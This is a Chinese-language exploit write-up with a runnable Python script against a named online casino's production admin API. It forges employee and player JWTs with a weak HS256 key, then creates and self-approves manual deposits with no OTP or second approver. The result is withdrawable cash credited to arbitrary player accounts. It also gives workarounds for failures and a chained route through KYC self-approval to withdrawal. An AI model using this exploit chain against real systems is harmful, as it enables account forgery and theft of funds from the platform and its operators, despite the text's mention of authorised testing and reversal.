# 管理后台手工存款 create→approve 无 OTP 门 / 无 maker-checker → 单人注入可提现现金余额

## 原理
管理后台手工存款链路 = `POST /api/v1/admin/manual-deposits`（建单，status=PENDING）→ `PATCH /api/v1/admin/manual-deposits/{id}/approve`（审批，status=APPROVED 并即时入账）。该链路缺两道控制：
1. **无 OTP 验证码门**：建单/审批响应均不含 BALANCE_EDIT_OTP_REQUIRED / APPROVAL_OTP_REQUIRED 之类挑战字段（对照：同后台 /api/v1/admin/balance-adjustments 的现金增加已被 BALANCE_EDIT_OTP 门拦截、400 返回 OTP 挑战）——manual-deposits 构成对该修复的**等价绕过**；
2. **无 maker-checker**：不强制第二名员工审批，同一会话可建单并自审，响应里 `createdByEmployeeId == processedByEmployeeId`。

`applyWagering:false` + `currency:wulfCash`（真余额币种）入金直接计入 `redeemableWulfCash`（可提现），不锁进 bonus。结果：**单个员工凭证即可向任意玩家注入任意金额可提现现金并立即提现**。

可逆性：已 APPROVED 的单据仍可 `PATCH /{id}/reject`（Reject & Reverse），精确反向该笔入账（实测 76→75，差分 -1）。

## 前置条件
- 一个具备 `wallet:manual-deposit` 权限的员工 Bearer。本平台 Employee JWT 为 HS256 弱密钥（见库内同目标「JWT 弱密钥」条目），可离线伪造：payload `{"sub":"<真实Admin角色员工UUID>","ver":1}`——sub 必须用真实有权限员工 UUID。
- 目标玩家 userId（UUID）：匿名 `GET /api/v1/games/global-wins?limit=100` 收割 username → `GET /api/v1/profile/{username}` 解析 UUID（见库内同目标条目）。
- 玩家账号需 `isActive:true` 才能读余额；停用号先 `PUT /api/v1/admin/profile/{id}` body `{"isActive":true}`，测完改回。
- 纪律：用自有/授权测试号 + 小额（amount=1）验证，验证完 Reject & Reverse 还原并恢复账号原状态。

## 步骤与判据
### 1) 建单（判据：201 PENDING，且响应无任何 OTP 挑战字段）
POST https://api.wulfcasino.com/api/v1/admin/manual-deposits
Authorization: Bearer <employee JWT>
Content-Type: application/json

{"userId":"0ca53aeb-1b0a-40bf-9e0a-20e6271fe047","amount":1,"currency":"wulfCash","applyWagering":false,"notes":"manual-deposit PoC (auto-reverted)"}
→ 201 {"id":"a378cdbe-0141-45ee-8303-476e122c4f05","status":"PENDING","createdByEmployeeId":"7625f359-0125-4a39-8334-c5b2a94ac43b"}
若 400 且含 BALANCE_EDIT_OTP_REQUIRED / APPROVAL_OTP_REQUIRED → 该端点已加 OTP 门，此路不通。

### 2) 同一会话审批（判据：200 APPROVED 且 processedByEmployeeId == createdByEmployeeId）
PATCH https://api.wulfcasino.com/api/v1/admin/manual-deposits/a378cdbe-.../approve
Authorization: Bearer <同一 employee JWT>
Content-Type: application/json

{}
→ 200 {"status":"APPROVED","processedByEmployeeId":"7625f359-...（与创建者同一账号）","processedAt":"..."}

### 3) 玩家侧确认「入账且可提现」
GET /api/v1/wallet/balance（玩家 JWT = HS256 {sub:<player_uuid>,ver:<tokenVersion>}）
→ wulfCash 与 redeemableWulfCash 同步 +amount、bonusWulfCash 不变（实测 75→76，两值均 76）
GET /api/v1/redeem/balance
→ {"redeemableWulfCash":76,"availableToWithdraw":76,"isKycVerified":true,"redeemLimits":{"minRedemptionChips":75,"dailyLimitAmount":2000}}

### 4) 还原（Reject & Reverse，判据：REJECTED + reversedAt，余额精确回落）
PATCH https://api.wulfcasino.com/api/v1/admin/manual-deposits/a378cdbe-.../reject
Content-Type: application/json

{"reason":"revert of PoC test deposit"}
→ 200 {"status":"REJECTED","reversedAt":"...","rejectionReason":"..."}；随后 /wallet/balance → 精确 -amount

## 一把梭脚本（Python）
```python
import jwt, requests

API    = "https://api.wulfcasino.com"
EMP    = "7625f359-0125-4a39-8334-c5b2a94ac43b"  # 真实 Admin 角色员工 UUID（具备 wallet:manual-deposit）
UID    = "0ca53aeb-1b0a-40bf-9e0a-20e6271fe047"  # 自有/授权测试玩家
SECRET = "<REDACTED>"  # HS256 弱签名密钥，见库内同目标「JWT 弱密钥」条目，勿原值入库

emp_tok = jwt.encode({"sub": EMP, "ver": 1}, SECRET, algorithm="HS256")
H = {"Authorization": f"Bearer {emp_tok}", "Content-Type": "application/json"}

# 0) 测试号若停用先恢复：PUT /api/v1/admin/profile/{UID} {"isActive": true}
# 1) 建单（判据：201 PENDING，无 OTP 字段）
dep = requests.post(f"{API}/api/v1/admin/manual-deposits", headers=H, json={
    "userId": UID, "amount": 1, "currency": "wulfCash",
    "applyWagering": False, "notes": "manual-deposit PoC (auto-reverted)"}).json()
assert dep["status"] == "PENDING" and "OTP" not in str(dep).upper()

# 2) 自审（同一 token，判据：processedBy == createdBy）
ok = requests.patch(f"{API}/api/v1/admin/manual-deposits/{dep['id']}/approve",
                    headers=H, json={}).json()
assert ok["status"] == "APPROVED" and ok["processedByEmployeeId"] == ok["createdByEmployeeId"]

# 3) 玩家侧核对（玩家 JWT 同源弱密钥可伪造）
p_tok = jwt.encode({"sub": UID, "ver": 0}, SECRET, algorithm="HS256")
bal = requests.get(f"{API}/api/v1/wallet/balance",
                   headers={"Authorization": f"Bearer {p_tok}"}).json()
assert bal["wulfCash"] == bal["redeemableWulfCash"]  # 未锁 bonus，可提现

# 4) Reject & Reverse 还原
rev = requests.patch(f"{API}/api/v1/admin/manual-deposits/{dep['id']}/reject",
                     headers=H, json={"reason": "revert of PoC deposit"}).json()
assert rev["status"] == "REJECTED" and "reversedAt" in rev
# 5) 恢复测试号原态：PUT /api/v1/admin/profile/{UID} {"isActive": false}
```

## 失败时的常见原因
- **401/403 建单**：JWT 验签不过，或角色缺 `wallet:manual-deposit` 权限 → 换具备该权限的角色/真实员工 UUID（实测 Admin 角色员工可用）。
- **建单 400 带 OTP 字段**：目标端点已打 OTP 门补丁 → 本条不适用，转攻其他入账原语。
- **approve 403 / 要求第二名员工**：个别实现强制 maker-checker → 核心判据就是 processedByEmployeeId 是否等于 createdByEmployeeId，相等即无职责分离。
- **读玩家余额 403/空**：玩家 isActive=false → 先 PUT /admin/profile/{id} {"isActive":true}。
- **余额涨了但不可提**：currency 用了 bonus 类币种或 applyWagering:true → 必须真余额币种（wulfCash）+ applyWagering:false。
- **reject 后余额未回落**：该实现 reject 不带 reverse（Reject & Reverse 是本平台特性，别处别指望）→ 用金额差分确认入账即可，不强求还原。

## 关联
- 同目标 /api/v1/admin/balance-adjustments 现金增加已被 BALANCE_EDIT_OTP 门拦截，本条为其等价绕过；
- 完整资金面组合链（均见库内同目标条目）：username→UUID 匿名解析 → Employee JWT 弱密钥伪造 → manual-deposits 注入可提现余额 → KYC approve 单方过审打开提现 KYC 闸门 → 提现/兑换。